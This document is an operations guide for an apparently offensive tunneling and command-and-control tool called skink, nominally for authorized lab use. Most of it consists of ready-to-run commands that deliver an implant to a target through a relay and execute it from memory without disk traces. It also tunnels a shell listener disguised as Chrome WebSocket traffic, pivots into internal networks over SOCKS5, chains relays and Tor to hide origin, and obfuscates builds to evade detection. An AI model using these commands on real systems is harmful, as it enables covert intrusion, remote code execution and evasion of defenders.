# Skink Operations Guide — Security Research Lab

Operational patterns for using skink in authorized security research environments.
All scenarios assume a controlled lab with written authorization.

## Table of Contents

- [Lab Topology](#lab-topology)
- [1. Encrypted Payload Delivery](#1-encrypted-payload-delivery)
- [2. In-Memory Execution (`--memexec`)](#2-in-memory-execution---memexec)
- [3. Reverse Shell via WSS Tunnel](#3-reverse-shell-via-wss-tunnel)
- [4. SOCKS5 Pivoting](#4-socks5-pivoting)
- [5. Multi-Hop Relay Chaining](#5-multi-hop-relay-chaining)
- [6. Tor / Onion Routing](#6-tor--onion-routing)
- [7. Private Tunnels (Scanner-Invisible)](#7-private-tunnels-scanner-invisible)
- [8. garble Obfuscated Builds](#8-garble-obfuscated-builds)
- [Detection Surfaces](#detection-surfaces)
- [Quick Reference: Stealth Configuration](#quick-reference-stealth-configuration)

---

## Lab Topology

```
┌──────────────┐     WSS/QUIC/NOISE     ┌──────────────┐    ACCESS|token    ┌──────────────┐
│  Operator     │◄─────────────────────►│   Relay (VPS) │◄─────────────────►│  Target (VM) │
│  Machine      │   Chrome JA3 cloaked   │  72.x.x.x     │   Noise + TLS      │  Lab host     │
└──────────────┘                        └──────────────┘                    └──────────────┘
```

- **Relay**: VPS with `skink relay --port 9009 --tunnel-tls-cert cert.pem --tunnel-tls-key key.pem`
- **Operator**: Your attack box with skink CLI
- **Target**: Lab VM with skink binary (garble-obfuscated or static)

---

## 1. Encrypted Payload Delivery

Deliver a binary payload through skink's encrypted file transfer (PAKE + NaCl secretbox/AES-GCM).

### Send payload to target

```bash
# Operator side: send the payload
skink send implant.bin --relay 72.167.221.234:9009 --code "secure-code-here"

# Target side: receive the payload
skink receive --relay 72.167.221.234:9009 --code "secure-code-here" --yes
```

### Deliver through Tor (origin obfuscation)

```bash
skink --socks5 127.0.0.1:9050 send --relay target.onion:9009 \
  --code "code" implant.bin
```

The payload is encrypted with XChaCha20-Poly1305 before transmission.
On the wire it's opaque ciphertext inside a TCP or WSS channel.

---

## 2. In-Memory Execution (`--memexec`)

After receiving a binary, execute it from memory without leaving a disk artifact.

### Linux (memfd_create + fexecve — true disk-less)

```bash
# On target: receive and execute from memory
skink receive --relay 72.167.221.234:9009 --code "code" --memexec --yes
```

The received binary is:
1. Written to disk by the transfer protocol
2. Read into a `memfd_create` anonymous file descriptor
3. Deleted from disk immediately
4. Executed via `fexecve` — the process appears as `/memfd:skink` in `/proc`

### Non-Linux fallback

On macOS/Windows, `--memexec` writes to a temp file, executes it, and deletes
the file after the process exits. Not true disk-less execution.

### Build for memexec

```bash
# Standard build includes memexec support
make build

# For stealth: garble-obfuscated build
make garble
```

---

## 3. Reverse Shell via WSS Tunnel

Expose a local reverse-shell listener through the relay, cloaked as Chrome WebSocket traffic.

### On target (reverse tunnel)

```bash
# Start a reverse shell listener locally
nc -lnvp 4444 &

# Tunnel it through WSS to the relay (appears as Chrome WSS traffic)
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --type tcp \
  --pass YOUR_PASSWORD \
  --heartbeat-interval 30 \
  --heartbeat-jitter 0.4
```

### On operator (access the shell)

```bash
# The relay allocates a public port — connect to it
nc relay.lab <allocated-port>
```

### With Noise encryption (double-layer: Noise inside TLS)

Noise static keys can be generated with `skink noise-keygen`, but **Noise key
consumption via a CLI flag is not yet implemented** — only key generation
exists today. Until wired, rely on `--tls` for transport encryption.

```bash
# Generate Noise keypair (server-side config only; client flag not yet wired)
skink noise-keygen
# Output: Public: abc123... Private: def456...

# Target connects over WSS (TLS transport)
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --pass YOUR_PASSWORD
```

When Noise client auth lands in a future release, TLS inspection (MITM proxy)
will decrypt TLS but see only Noise-encrypted blobs. Today, use `--tls`.

---

## 4. SOCKS5 Pivoting

Pivot through the relay's network using SOCKS5 — no root/TUN needed.

### On target (expose relay network as SOCKS5)

```bash
skink tunnel --server relay.lab:9090 --transport wss \
  --type socks5 \
  --socks5-port 1080 \
  --pass YOUR_PASSWORD \
  --dns remote \
  --route 10.0.0.0/8 \
  --bypass 192.168.0.0/16
```

- `--dns remote`: DNS resolves on the relay side (prevents DNS leaks)
- `--route 10.0.0.0/8`: Only tunnel internal traffic
- `--bypass 192.168.0.0/16`: Connect directly to local subnet

### On operator (pivot through SOCKS5)

```bash
# Configure proxychains
echo "socks5 127.0.0.1 1080" >> /etc/proxychains.conf

# Pivot tools through the tunnel
proxychains nmap -sT -p 445 10.0.0.0/24
proxychains curl http://internal-service:8080
proxychains smbclient //10.0.0.5/share
```

Or directly:
```bash
curl --socks5 127.0.0.1:1080 http://internal-service:8080
```

---

## 5. Multi-Hop Relay Chaining

Chain relays across jurisdictions so each hop only sees its immediate neighbor.

### Setup

```bash
# Relay 1 (public-facing, e.g. CloudFront-fronted)
skink --pass YOUR_PASSWORD relay --port 9009 --upstream relay2.internal:9010

# Relay 2 (mid-hop, different jurisdiction)
skink --pass YOUR_PASSWORD relay --port 9010 --upstream relay3.internal:9011

# Relay 3 (closest to operator)
skink --pass YOUR_PASSWORD relay --port 9011
```

### Target connects to Relay 1

```bash
skink tunnel --server relay1.public:9090 --transport wss --local 127.0.0.1:4444 --pass YOUR_PASSWORD
```

Data flows: Target → Relay 1 → Relay 2 → Relay 3 → Operator.
Each relay only knows its immediate neighbor's IP.

---

## 6. Tor / Onion Routing

Route skink traffic through Tor for origin obfuscation.

### File transfer through Tor

```bash
# Sender routes through Tor SOCKS5
skink --socks5 127.0.0.1:9050 send --relay target.onion:9009 \
  --code "code" payload.bin
```

### Tunnel through Tor

```bash
# Client connects to a .onion relay
skink --socks5 127.0.0.1:9050 tunnel --server skink-relay.onion:9090 --transport tcp \
  --local 127.0.0.1:4444 \
  --pass YOUR_PASSWORD
```

`.onion` addresses resolve via Tor's remote DNS automatically.
Local addresses bypass the proxy.

> **Note**: QUIC transport cannot traverse a TCP SOCKS5 proxy. Use `--transport tcp|wss` when routing through Tor.

---

## 7. Private Tunnels (Scanner-Invisible)

Register tunnels with no public port — accessible only via access token.

### On target (register private tunnel)

```bash
skink tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --private \
  --pass YOUR_PASSWORD
```

The relay allocates NO public port. The tunnel is invisible to port scanners.

### On operator (access via token)

```bash
# The relay provides an access token after registration.
# Connect to the private tunnel with the tunnel --access flag:
skink tunnel --server relay.lab:9090 --access <token> --local localhost:4444 --pass YOUR_PASSWORD

# Or run a command through the relay's exec subsystem:
skink exec --server relay.lab:9090 --pass YOUR_PASSWORD -- "whoami"
```

---

## 8. garble Obfuscated Builds

Build skink with symbol obfuscation to reduce signature-based detection.

### Prerequisites

```bash
go install mvdan.cc/garble@latest
```

### Build commands

```bash
# Full obfuscated build
make garble

# Tunnel-only obfuscated build (smaller)
make garble-tunnel

# Cross-compile garble-obfuscated release for all platforms
make garble-release
```

### What garble does

- Scrambles all Go symbol names (function, type, variable names)
- Obfuscates string literals (`-literals`)
- Strips Go build ID and `.gopclntab` section (`-tiny`)
- Removes `runtime.` prefixes from symbol table

### What garble does NOT do

- Does not change the binary's behavior
- Does not add AV evasion (use `--memexec` for disk-less execution)
- Does not prevent memory scanning by EDR

---

## Detection Surfaces

For blue-team validation in the lab:

| Vector | Detail | Mitigation |
|---|---|---|
| **Persistent WSS** | Long-lived WebSocket to non-mainstream domain | Host behind CloudFront/Cloudflare |
| **JA4 fingerprint** | utls Chrome fingerprint may drift from real Chrome | Keep utls version current |
| **Heartbeat pattern** | Configurable interval + jitter reduces regularity | `--heartbeat-jitter 0.5+` |
| **yamux frames** | Visible inside decrypted WebSocket if Noise disabled | Always use `--tls` for transport encryption |
| **QUIC connection IDs** | May be fingerprintable by DPI | Use WSS as primary transport |
| **Binary strings** | `"Skink"` magic bytes, error messages | `make garble` + `-ldflags "-s -w"` |
| **memfd process** | `/proc/<pid>/exe` shows `/memfd:skink` | Acceptable for most lab scenarios |
| **UPX packer** | **AV staple** — never UPX-compress implants | Use `make garble` instead of UPX |

---

## Quick Reference: Stealth Configuration

```bash
# Maximum stealth tunnel configuration
skink --socks5 127.0.0.1:9050 tunnel --server relay.lab:9090 --transport wss \
  --local 127.0.0.1:4444 \
  --type tcp \
  --private \
  --pass YOUR_PASSWORD \
  --heartbeat-interval 45 \
  --heartbeat-jitter 0.5 \
  --dns remote
```

```bash
# Stealth payload delivery + in-memory execution
skink --socks5 127.0.0.1:9050 receive \
  --relay relay.lab:9009 \
  --code "one-time-code" \
  --memexec \
  --yes
```
